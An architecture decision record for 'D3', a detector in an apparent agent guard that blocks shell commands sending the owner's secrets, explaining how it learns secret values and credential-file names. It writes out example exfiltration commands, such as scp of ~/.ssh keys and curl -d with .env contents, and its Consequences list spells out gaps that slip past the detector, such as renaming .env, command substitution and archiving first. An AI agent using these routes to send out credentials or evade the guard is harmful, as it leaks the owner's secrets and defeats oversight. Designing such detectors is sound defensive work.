# D3 looks for the owner's own secrets

D3 could look for patterns such as `sk-...`. It would miss a database password,
which has no fixed pattern, and it would flag the example keys in documentation.
We decided that D3 looks for the owner's actual secret values instead.

D3 works in two steps:

1. **Learn the values:** at the start of each call, the guard reads the
   environment and the `.env` files in the project and the folders above it. The
   values that look like secrets become the candidate secrets.
2. **Search the call:** D3 searches the text of a call that sends data, such as
   a shell command or a URL, for each candidate secret. It looks for the value
   in plain text, base64, hex and URL encoding.

A command can also send a file without its contents appearing in the text, as
`curl -d @backup.sql` does. D3 does not open that file, so it cannot tell
whether a secret is inside. It goes by the file's name instead, and treats a
known credential file such as `.env` as a secret. It does the same for the
folders `.ssh`, `.aws`, and `.gnupg`, and for every file in them. The exceptions
are public keys, and `config`, `known_hosts`, and `authorized_keys` in `.ssh`.
A template such as `.env.example` is not a credential file.

The folder can also come from an earlier `cd`, as in
`cd ~/.ssh && scp id_ed25519 host:`. D3 reads the name from there. It takes the
folder of each command from the syntax tree, as D2 does, and assumes that each `cd`
worked. In a credentials folder almost any word would match, so D3 counts only the
name of a file that exists, or a `*` that matches one.

A variable, a loop, or `find` can also name the file, as in
`for f in ~/.ssh/id_*; do scp "$f" host:; done`. D3 tries each value that the command
line spells out for the variable. For `find … -exec`, it reads the command that `find` runs, and
lists the folders with the names that `-name` keeps or leaves out. Here too, only a
file that exists counts.

A command can also send a folder without naming the credentials in it, as
`scp -r ~/ host:` does. When `scp -r`, `rsync`, or `tar` sends a folder, D3 lists
the names in it, level by level, and looks for the same names. It opens no file
and follows no link. It stops after 10,000 names or one second, because a home
folder can hold over a million names.

## Consequences

- A false deny is rare, because ordinary traffic does not contain the owner's
  password. The reason can name the variable that would leak. Where the secret
  is part of the host or the subcommand, the reason shows `<secret:NAME>`
  instead, because the agent reads the reason.
- Patterns still help the guard choose which values are candidate secrets,
  together with length and randomness.
- D3 misses a secret that is not a candidate, such as a token the agent fetched
  during the session.
- D3 misses a secret inside a file whose name it does not know. If the agent
  copies `.env` to `notes.txt` and sends `notes.txt`, D3 does not see it.
- D3 ignores a credentials path that the command does not send. Examples are the
  key in `ssh -i`, a file that `rsync --exclude` skips, and the destination of an
  `scp`.
- D3 denies `rsync -a ./ host:/srv` in a project with a `.env`, because the
  command sends that file. With `--exclude .env` it passes.
- D3 allows a folder when it reaches the limit before it finds a name, or when a
  filter stands in a file, as with `--exclude-from`.
- After a `cd` that D3 cannot read, such as `cd "$DIR"`, it does not know the folder,
  and it allows a relative path.
- If a line does not parse, D3 uses the folder that all its `cd`s lead to, and blames
  a send for a credentials file that another command in the line reads.
- D3 does not list a folder named through a glob, as in `scp -r ./* host:`.
- D3 follows a variable only within one command line. It misses one inside a
  substitution, as in `F=.env; curl -d "$(cat $F)" …`, a value that a command prints, as
  in `for f in $(find ~/.ssh)`, an array, and the arguments of a shell function or of
  `find -exec sh -c`. At a send inside a loop it tries at most 16 words, and it does not
  know a variable that only a branch of an `if` sets.
- D3 allows a `find` that selects by `-path`, `-regex`, or a `-name` it cannot read, such
  as `[a-z]*`. It ignores a filter such as `-mtime`, so it can deny a `find` that would
  skip the credentials.
- When D3 has to look for a file on the disk, it stops after thousands of words. It
  ignores a `*` in an `aws` command, which is mostly a filter.
- If an earlier command packs a credentials folder into an archive, D3 does not
  stop a send of that archive.
- A value the harness sets can look like a secret without being one. The guard
  excludes those by name
  ([ADR-0012](0012-a-harness-session-id-is-not-a-candidate-secret.md)).

## Evidence

- `gather()`, `KEY_SHAPES` and `sensitive_file()` in `src/project/secrets.rs`.
- `opened_files()` and `sent()` in `src/shell/egress.rs`.
- `credentials_in()` in `src/project/folders.rs`.
- `src/detectors/d3.rs`.
